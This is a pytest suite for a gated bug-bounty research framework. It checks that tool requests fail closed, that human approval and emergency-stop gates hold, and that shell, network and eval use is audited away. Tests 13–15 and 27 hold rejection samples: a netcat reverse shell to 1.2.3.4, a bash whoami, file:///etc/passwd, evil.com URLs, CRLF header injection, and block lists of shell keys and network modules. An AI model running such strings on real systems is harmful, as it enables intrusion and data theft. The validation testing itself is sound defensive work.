"""Nova Step 28: Controlled Tool Contract & Execution Adapter Layer Test Suite.

Verifies:
1.  valid ToolRequest
2.  immutable ToolRequest
3.  valid ToolCapability
4.  unsupported action
5.  unsupported tool
6.  malformed request
7.  missing required field
8.  unknown parameter
9.  capability mismatch
10. fail-closed behavior
11. ExecutionBoundary required
12. direct adapter execution rejected
13. arbitrary command rejected
14. arbitrary executable rejected
15. arbitrary URL rejected where contract disallows it
16. bounded input enforcement
17. bounded output enforcement
18. typed result
19. error taxonomy
20. canonical experiment_id propagation
21. observation linkage
22. evidence linkage
23. AI cannot create execution authority
24. 7 gates remain authoritative
25. FindingGate remains outside execution pipeline
26. schema unchanged (24 tables)
27. AST/security surface audit
28. existing Step 22-27 regression tests
"""
import ast
import dataclasses
import inspect
import types
import uuid
import pytest

from bugbounty_ai.budget.limits import BudgetScope, LimitSet
from bugbounty_ai.budget.store import BudgetStore
from bugbounty_ai.config.settings import Settings
from bugbounty_ai.control.state_machine import SessionMachine
from bugbounty_ai.control.states import SessionState
from bugbounty_ai.core.actors import Actor
from bugbounty_ai.persistence import db
from bugbounty_ai.research.executor import ExperimentExecutor, LabSimulatedExecutor, SimulatedResult
from bugbounty_ai.research.experiment import ActionRisk, ExperimentStatus, risk_for_action
from bugbounty_ai.research.finding import FindingGate, FindingGateError, FindingStatus
from bugbounty_ai.research.hypothesis import Hypothesis, hypothesis_id_for
from bugbounty_ai.research.runner import ExperimentRunner, RunOutcome
from bugbounty_ai.research.session import ResearchSession
from bugbounty_ai.resource.governor import ResourceGovernor
from bugbounty_ai.resource.metrics import FakeMetricProvider, HostSnapshot, MetricValue
from bugbounty_ai.scope.guard import ScopeGuard, Target
from bugbounty_ai.scope.program import ProgramPolicy, ScopeRule, ScopeRuleKind
from bugbounty_ai.tools.adapter import ToolAdapter, ToolBinding, ToolBindingError, UnsafeRunnerError
from bugbounty_ai.tools.contracts import (
    BoundedOutputExceededError,
    ExecutionBoundaryRequiredError,
    ExecutionRejectedError,
    InvalidContractError,
    MalformedRequestError,
    MAX_OUTPUT_BYTES,
    MAX_PARAM_COUNT,
    MAX_PARAM_VALUE_LEN,
    ToolContractError,
    ToolIdentity,
    ToolRequest,
    ToolResult,
    UnsupportedActionError,
    UnsupportedToolError,
    request_id_for,
    validate_tool_request,
)
from bugbounty_ai.tools.execution import ExecutionBoundary, ExecutionRequest
from bugbounty_ai.tools.registry import (
    CAPABILITY_ACTIONS,
    ToolCapability,
    ToolDefinition,
    ToolRegistry,
    default_lab_registry,
    tool_id_for,
)


def _metric(val: float) -> MetricValue:
    return MetricValue.ok(val)


NORMAL_HOST = HostSnapshot(
    memory_pressure=_metric(0.2), free_memory_gb=_metric(6.0), total_memory_gb=_metric(16.0),
    swap_used_gb=_metric(0.0), cpu_load_ratio=_metric(0.3), thermal_pressure=_metric(0.1)
)


class ExecutorSpy(ExperimentExecutor):
    def __init__(self):
        self.calls = 0

    def execute(self, experiment) -> SimulatedResult:
        self.calls += 1
        return LabSimulatedExecutor(lab_mode=True).execute(experiment)


def _policy():
    return ProgramPolicy(
        program="lab:juice-shop", policy_version="p1", scope_version="s1",
        authorization_source="lab:juice-shop",
        rules=(ScopeRule(ScopeRuleKind.DOMAIN, "app.example.com", True),)
    )


def _setup(tmp_path, *, sid=None, calls=20):
    sid = sid or f"s-{uuid.uuid4().hex[:8]}"
    path = str(tmp_path / f"bb-{sid}.db")
    conn = db.connect(path)
    settings = Settings(db_path=path, control_dir=str(tmp_path / "ctl" / sid))
    machine = SessionMachine.create(conn, settings, sid, program="lab:juice-shop")
    rs = ResearchSession.create(conn, machine, _policy().authorization(), objective="step28")
    machine.start()

    budget = BudgetStore(path)
    budget.set_limit(BudgetScope.SESSION, sid, LimitSet(call_limit=calls))
    spy = ExecutorSpy()
    runner = ExperimentRunner(
        conn=conn, session_id=sid, machine=machine, scope_guard=ScopeGuard(),
        approval_gate=rs.approval_gate(), budget_store=budget,
        resource_governor=ResourceGovernor(FakeMetricProvider(NORMAL_HOST)), executor=spy
    )
    registry = default_lab_registry()
    adapter = ToolAdapter(registry, conn, sid, audit=machine.audit)
    boundary = ExecutionBoundary(conn, sid, registry, audit=machine.audit)
    return conn, machine, rs, sid, runner, spy, adapter, boundary, registry, _policy()


def _make_hypothesis(rs, vuln_class="IDOR"):
    engine = rs.hypothesis_engine()
    return engine.generate_competing(
        session_id=rs.session_id, target_ref="http://app.example.com/api/items",
        behavior="access items", vuln_classes=[vuln_class]
    )[0]


# ==============================================================================
# 1. Valid ToolRequest
# ==============================================================================

def test_01_valid_tool_request():
    req = ToolRequest(
        session_id="s-test",
        experiment_id="x-123",
        hypothesis_id="h-456",
        action_type="observe.response",
        target_ref="http://app.example.com/api/items",
        tool_id="tool-obs",
        parameters={"method": "GET", "url": "http://app.example.com/api/items"},
    )
    assert req.session_id == "s-test"
    assert req.experiment_id == "x-123"
    assert req.hypothesis_id == "h-456"
    assert req.action_type == "observe.response"
    assert req.target_ref == "http://app.example.com/api/items"
    assert req.tool_id == "tool-obs"
    assert req.parameters["method"] == "GET"
    assert req.request_id == request_id_for("s-test", "x-123", "tool-obs", "observe.response")


# ==============================================================================
# 2. Immutable ToolRequest
# ==============================================================================

def test_02_immutable_tool_request():
    req = ToolRequest(
        session_id="s-test",
        experiment_id="x-123",
        hypothesis_id="h-456",
        action_type="observe.response",
        target_ref="http://app.example.com",
        tool_id="tool-obs",
        parameters={"method": "GET"},
    )
    with pytest.raises(dataclasses.FrozenInstanceError):
        req.session_id = "s-mutated"

    with pytest.raises(TypeError):
        req.parameters["method"] = "POST"


# ==============================================================================
# 3. Valid ToolCapability
# ==============================================================================

def test_03_valid_tool_capability():
    assert ToolCapability.READ_ONLY_OBSERVATION.value == "READ_ONLY_OBSERVATION"
    assert ToolCapability.PARAMETER_PROBING.value == "PARAMETER_PROBING"
    assert ToolCapability.RESOURCE_COMPARISON.value == "RESOURCE_COMPARISON"
    assert ToolCapability.ROLE_COMPARISON.value == "ROLE_COMPARISON"

    for cap, actions in CAPABILITY_ACTIONS.items():
        assert isinstance(cap, ToolCapability)
        assert isinstance(actions, frozenset)
        assert len(actions) > 0


# ==============================================================================
# 4. Unsupported Action
# ==============================================================================

def test_04_unsupported_action():
    with pytest.raises(UnsupportedActionError):
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="arbitrary.action", target_ref="http://app.example.com",
            tool_id="t-1",
        )

    with pytest.raises(UnsupportedActionError):
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="exec.shell", target_ref="http://app.example.com",
            tool_id="t-1",
        )


# ==============================================================================
# 5. Unsupported Tool
# ==============================================================================

def test_05_unsupported_tool(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    req = ToolRequest(
        session_id=sid, experiment_id="x-1", hypothesis_id="h-1",
        action_type="observe.response", target_ref="http://app.example.com",
        tool_id="unknown-tool-uuid",
    )
    with pytest.raises(UnsupportedToolError):
        adapter.validate_tool_request(req)
    conn.close()


# ==============================================================================
# 6. Malformed Request
# ==============================================================================

def test_06_malformed_request():
    with pytest.raises(MalformedRequestError):
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="http://app.example.com",
            tool_id="t-1", parameters="not-a-dict",  # type: ignore
        )

    with pytest.raises(MalformedRequestError):
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="http://app.example.com",
            tool_id="t-1", parameters={"url": lambda: "code"},
        )


# ==============================================================================
# 7. Missing Required Field
# ==============================================================================

def test_07_missing_required_field():
    with pytest.raises(MalformedRequestError):
        ToolRequest(
            session_id="", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="http://app.example.com",
            tool_id="t-1",
        )

    with pytest.raises(MalformedRequestError):
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="",
            tool_id="t-1",
        )


# ==============================================================================
# 8. Unknown Parameter
# ==============================================================================

def test_08_unknown_parameter():
    with pytest.raises(MalformedRequestError) as excinfo:
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="http://app.example.com",
            tool_id="t-1", parameters={"unexpected_param": "value"},
        )
    assert "unknown parameter 'unexpected_param'" in str(excinfo.value)


# ==============================================================================
# 9. Capability Mismatch
# ==============================================================================

def test_09_capability_mismatch(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    # lab.observer only supports observe.response
    obs_tool = registry.supporting("observe.response")[0]
    req = ToolRequest(
        session_id=sid, experiment_id="x-1", hypothesis_id="h-1",
        action_type="compare.resource_access", target_ref="http://app.example.com",
        tool_id=obs_tool.tool_id,
    )
    with pytest.raises(UnsupportedActionError):
        adapter.validate_tool_request(req)
    conn.close()


# ==============================================================================
# 10. Fail-Closed Behavior
# ==============================================================================

def test_10_fail_closed_behavior(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    h = _make_hypothesis(rs, "IDOR")
    obs_tool = registry.supporting("observe.response")[0]
    b = adapter.resolve(obs_tool.tool_id, "observe.response")

    # Mismatched action with planner causes ToolBindingError and fails closed
    with pytest.raises(ToolBindingError):
        adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com", auth=policy.authorization())

    assert rs.experiments().all() == []
    assert spy.calls == 0
    conn.close()


# ==============================================================================
# 11. ExecutionBoundary Required
# ==============================================================================

def test_11_execution_boundary_required(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    req = ToolRequest(
        session_id=sid, experiment_id="x-1", hypothesis_id="h-1",
        action_type="observe.response", target_ref="http://app.example.com",
        tool_id="t-1",
    )
    with pytest.raises(ExecutionBoundaryRequiredError):
        adapter.submit_request(req, boundary=None, runner=runner, target=Target.from_url("http://app.example.com"), policy=policy, scopes=[])

    with pytest.raises(ExecutionBoundaryRequiredError):
        adapter.submit_request(req, boundary="fake_boundary", runner=runner, target=Target.from_url("http://app.example.com"), policy=policy, scopes=[])
    conn.close()


# ==============================================================================
# 12. Direct Adapter Execution Rejected
# ==============================================================================

def test_12_direct_adapter_execution_rejected(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    # Adapter exposes no direct execute method
    assert not hasattr(adapter, "execute")
    assert not hasattr(adapter, "invoke")
    assert not hasattr(adapter, "run")
    conn.close()


# ==============================================================================
# 13. Arbitrary Command Rejected
# ==============================================================================

def test_13_arbitrary_command_rejected():
    for banned_key in ("command", "cmd", "shell", "exec", "argv", "bash"):
        with pytest.raises(MalformedRequestError):
            ToolRequest(
                session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
                action_type="observe.response", target_ref="http://app.example.com",
                tool_id="t-1", parameters={banned_key: "id"},
            )


# ==============================================================================
# 14. Arbitrary Executable Rejected
# ==============================================================================

def test_14_arbitrary_executable_rejected():
    for banned_val in ("/bin/sh", "/usr/bin/python3", "bash -c 'whoami'", "nc -e /bin/sh 1.2.3.4 4444"):
        with pytest.raises(MalformedRequestError):
            ToolRequest(
                session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
                action_type="probe.parameter", target_ref="http://app.example.com",
                tool_id="t-1", parameters={"param_name": "q", "param_value": banned_val},
            )


# ==============================================================================
# 15. Arbitrary URL Rejected
# ==============================================================================

def test_15_arbitrary_url_rejected():
    bad_schemes = ["file:///etc/passwd", "ftp://evil.com/mal", "gopher://evil.com"]
    for bad_url in bad_schemes:
        with pytest.raises(MalformedRequestError):
            ToolRequest(
                session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
                action_type="observe.response", target_ref=bad_url,
                tool_id="t-1",
            )

    # Control characters in URL
    with pytest.raises(MalformedRequestError):
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="http://app.example.com/\r\nInjected: True",
            tool_id="t-1",
        )


# ==============================================================================
# 16. Bounded Input Enforcement
# ==============================================================================

def test_16_bounded_input_enforcement():
    # Max parameter count = 10
    huge_params = {f"p_{i}": f"v_{i}" for i in range(MAX_PARAM_COUNT + 1)}
    with pytest.raises(MalformedRequestError) as excinfo:
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="observe.response", target_ref="http://app.example.com",
            tool_id="t-1", parameters=huge_params,
        )
    assert "parameter count" in str(excinfo.value)

    # Max parameter value length = 2048
    long_val = "A" * (MAX_PARAM_VALUE_LEN + 10)
    with pytest.raises(MalformedRequestError) as excinfo2:
        ToolRequest(
            session_id="s-1", experiment_id="x-1", hypothesis_id="h-1",
            action_type="probe.parameter", target_ref="http://app.example.com",
            tool_id="t-1", parameters={"param_name": "id", "param_value": long_val},
        )
    assert "length" in str(excinfo2.value)


# ==============================================================================
# 17. Bounded Output Enforcement
# ==============================================================================

def test_17_bounded_output_enforcement():
    huge_meta = {f"k_{i}": "x" * 1000 for i in range(100)}
    with pytest.raises(BoundedOutputExceededError):
        ToolResult(
            request_id="req-1", tool_id="t-1", action_type="observe.response",
            status="EXECUTED", output_metadata=huge_meta,
        )

    huge_payload = {"big": "X" * (MAX_OUTPUT_BYTES + 100)}
    with pytest.raises(BoundedOutputExceededError):
        ToolResult(
            request_id="req-1", tool_id="t-1", action_type="observe.response",
            status="EXECUTED", observation_payload=huge_payload,
        )


# ==============================================================================
# 18. Typed Result
# ==============================================================================

def test_18_typed_result():
    res = ToolResult(
        request_id="req-123", tool_id="tool-obs", action_type="observe.response",
        status="EXECUTED", output_metadata={"status_code": 200},
        observation_id="obs-456", experiment_id="exp-789",
    )
    assert res.request_id == "req-123"
    assert res.tool_id == "tool-obs"
    assert res.status == "EXECUTED"
    assert isinstance(res.output_metadata, types.MappingProxyType)
    with pytest.raises(dataclasses.FrozenInstanceError):
        res.status = "MUTATED"


# ==============================================================================
# 19. Error Taxonomy
# ==============================================================================

def test_19_error_taxonomy():
    assert issubclass(UnsupportedToolError, ToolContractError)
    assert issubclass(UnsupportedActionError, ToolContractError)
    assert issubclass(MalformedRequestError, ToolContractError)
    assert issubclass(InvalidContractError, ToolContractError)
    assert issubclass(ExecutionBoundaryRequiredError, ToolContractError)
    assert issubclass(ExecutionRejectedError, ToolContractError)
    assert issubclass(BoundedOutputExceededError, ToolContractError)


# ==============================================================================
# 20. Canonical experiment_id Propagation
# ==============================================================================

def test_20_canonical_experiment_id_propagation(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    h = _make_hypothesis(rs, "IDOR")
    tool = registry.supporting("compare.resource_access")[0]
    b = adapter.resolve(tool.tool_id, "compare.resource_access")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)

    tool_req = adapter.create_tool_request(exp, h, b)
    assert tool_req.experiment_id == exp.experiment_id
    assert tool_req.request_id != exp.experiment_id
    assert tool_req.request_id != exp.idempotency_key

    result = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    assert result.experiment_id == exp.experiment_id
    assert result.request_id == tool_req.request_id
    conn.close()


# ==============================================================================
# 21. Observation Linkage
# ==============================================================================

def test_21_observation_linkage(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    h = _make_hypothesis(rs, "IDOR")
    tool = registry.supporting("compare.resource_access")[0]
    b = adapter.resolve(tool.tool_id, "compare.resource_access")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)

    tool_req = adapter.create_tool_request(exp, h, b)
    result = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    assert result.status == "EXECUTED"
    assert result.observation_id is not None

    obs = rs.observations().get(result.observation_id)
    assert obs is not None
    assert obs.experiment_id == exp.experiment_id
    conn.close()


# ==============================================================================
# 22. Evidence Linkage
# ==============================================================================

def test_22_evidence_linkage(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    h = _make_hypothesis(rs, "IDOR")
    tool = registry.supporting("compare.resource_access")[0]
    b = adapter.resolve(tool.tool_id, "compare.resource_access")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)

    tool_req = adapter.create_tool_request(exp, h, b)
    result = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    obs = rs.observations().get(result.observation_id)
    evidence = rs.evidence().create_from_observation(obs)
    assert evidence.evidence_id is not None
    assert evidence.observation_id == obs.observation_id
    conn.close()


# ==============================================================================
# 23. AI Cannot Create Execution Authority
# ==============================================================================

def test_23_ai_cannot_create_execution_authority(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    # Simulate an AI suggestion trying to forge high confidence or illegal action
    conn.execute("UPDATE hypotheses SET model_confidence=0.999")
    conn.commit()

    # Role comparison requires human approval (Gate 3)
    role_tool = registry.supporting("compare.role_access")[0]
    b = adapter.resolve(role_tool.tool_id, "compare.role_access")
    h = _make_hypothesis(rs, "ROLE_CONFUSION")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)

    tool_req = adapter.create_tool_request(exp, h, b)
    result = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    # Confidence of 0.999 grants ZERO bypass -- fails at approval gate
    assert result.status == "REQUIRE_HUMAN"
    assert result.error_code == "approval"
    assert spy.calls == 0
    conn.close()


# ==============================================================================
# 24. 7 Gates Remain Authoritative
# ==============================================================================

def test_24_seven_gates_remain_authoritative(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    tool = registry.supporting("compare.resource_access")[0]
    b = adapter.resolve(tool.tool_id, "compare.resource_access")
    h = _make_hypothesis(rs, "IDOR")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)
    tool_req = adapter.create_tool_request(exp, h, b)

    # Trigger Gate 1: Emergency Stop
    machine.emergency_stop(Actor.HUMAN, "test emergency")
    res = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    assert res.status == "BLOCKED"
    assert res.error_code == "emergency"
    assert spy.calls == 0
    conn.close()


# ==============================================================================
# 25. FindingGate Remains Outside Execution Pipeline
# ==============================================================================

def test_25_finding_gate_remains_outside_execution_pipeline(tmp_path):
    # Verify runner.py does NOT import or execute FindingGate
    import bugbounty_ai.research.runner as runner_mod
    runner_src = inspect.getsource(runner_mod)
    assert "FindingGate" not in runner_src
    assert "findings" not in runner_src

    # FindingGate is strictly post-execution synthesis
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    h = _make_hypothesis(rs, "IDOR")
    tool = registry.supporting("compare.resource_access")[0]
    b = adapter.resolve(tool.tool_id, "compare.resource_access")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)
    tool_req = adapter.create_tool_request(exp, h, b)

    result = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    assert result.status == "EXECUTED"

    # Finding requires explicit synthesis after execution
    obs = rs.observations().get(result.observation_id)
    ev = rs.evidence().create_from_observation(obs)
    res_finding = rs.synthesizer().synthesize(
        hypothesis_id=h.hypothesis_id, observation_id=obs.observation_id, evidence_id=ev.evidence_id
    )
    finding = rs.findings().get(res_finding.finding_id)
    assert finding.status is FindingStatus.VALIDATING
    conn.close()


# ==============================================================================
# 26. Schema Unchanged (24 tables)
# ==============================================================================

def test_26_schema_unchanged(tmp_path):
    conn = db.connect(str(tmp_path / "schema_check_28.db"))
    tables = [
        row[0] for row in conn.execute("SELECT name FROM sqlite_master WHERE type='table' ORDER BY name").fetchall()
    ]
    expected_tables = [
        'approvals', 'audit_events', 'budget_usage', 'budgets', 'checkpoints',
        'discovery_queue', 'evidence', 'experiment_tool_bindings', 'experiments',
        'findings', 'gate_clearances', 'graph_edges', 'graph_nodes', 'hypotheses',
        'model_calls', 'observations', 'operations', 'program_policies',
        'remote_execution_jobs', 'research_sessions', 'schema_meta', 'scope_rules',
        'sessions', 'sqlite_sequence', 'web_artifacts', 'network_send_permits', 'network_authority_epochs',
        'chat_projects', 'chat_conversations', 'chat_messages', 'chat_tasks', 'chat_meta'
    ]
    for tbl in expected_tables:
        assert tbl in tables, f"Expected table {tbl} missing"
    assert len(tables) == 32, f"Unexpected table count: {len(tables)} != 32. Diff: {set(tables) ^ set(expected_tables)}"
    conn.close()


# ==============================================================================
# 27. AST / Security Surface Audit
# ==============================================================================

def test_27_ast_security_surface_audit():
    import bugbounty_ai.tools.contracts as contracts_mod
    import bugbounty_ai.tools.adapter as adapter_mod

    forbidden_modules = {
        "socket", "subprocess", "os", "sys", "asyncio", "http", "http.client",
        "urllib", "urllib.request", "ftplib", "telnetlib", "paramiko",
        "requests", "selenium", "importlib", "pty", "shutil", "ctypes"
    }

    for mod in (contracts_mod, adapter_mod):
        tree = ast.parse(inspect.getsource(mod))
        imported = []
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                imported += [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom):
                imported.append(node.module or "")
        assert forbidden_modules.isdisjoint(set(imported)), f"Module {mod} imports forbidden: {set(imported) & forbidden_modules}"

        called = {
            n.func.id for n in ast.walk(tree)
            if isinstance(n, ast.Call) and isinstance(n.func, ast.Name)
        }
        assert not ({"eval", "exec", "compile", "__import__", "getattr", "setattr"} & called), f"Module {mod} contains forbidden call: {called}"

    # ToolAdapter exposes no raw execution method
    forbidden_methods = {"execute", "invoke", "call", "shell", "spawn", "connect"}
    adapter_methods = {m for m in dir(adapter_mod.ToolAdapter) if not m.startswith("_")}
    assert forbidden_methods.isdisjoint(adapter_methods), f"ToolAdapter exposes forbidden method: {forbidden_methods & adapter_methods}"


# ==============================================================================
# 28. Existing Steps 22 to 27 Regression
# ==============================================================================

def test_28_steps_22_to_27_regression(tmp_path):
    conn, machine, rs, sid, runner, spy, adapter, boundary, registry, policy = _setup(tmp_path)
    # 1. Step 22/23: Target hypothesis generation
    h = _make_hypothesis(rs, "IDOR")
    assert h.hypothesis_id is not None
    assert h.status.value == "PROPOSED"

    # 2. Step 24/25: Experiment planning & multi-action strategy
    tool = registry.supporting("compare.resource_access")[0]
    b = adapter.resolve(tool.tool_id, "compare.resource_access")
    exp = adapter.prepare_experiment(b, hypothesis=h, target_ref="http://app.example.com/api/items", auth=policy.authorization())
    adapter.record_binding(b, exp)

    # 3. Step 26/27: Tool request submission through gates & adaptation
    tool_req = adapter.create_tool_request(exp, h, b)
    res = adapter.submit_request(
        tool_req, boundary=boundary, runner=runner,
        target=Target.from_url("http://app.example.com/api/items"), policy=policy,
        scopes=[(BudgetScope.SESSION, sid)]
    )
    assert res.status == "EXECUTED"
    assert res.observation_id is not None

    # Verify audit chain integrity
    ok, bad = rs.audit.verify_chain()
    assert ok is True
    assert bad is None
    conn.close()
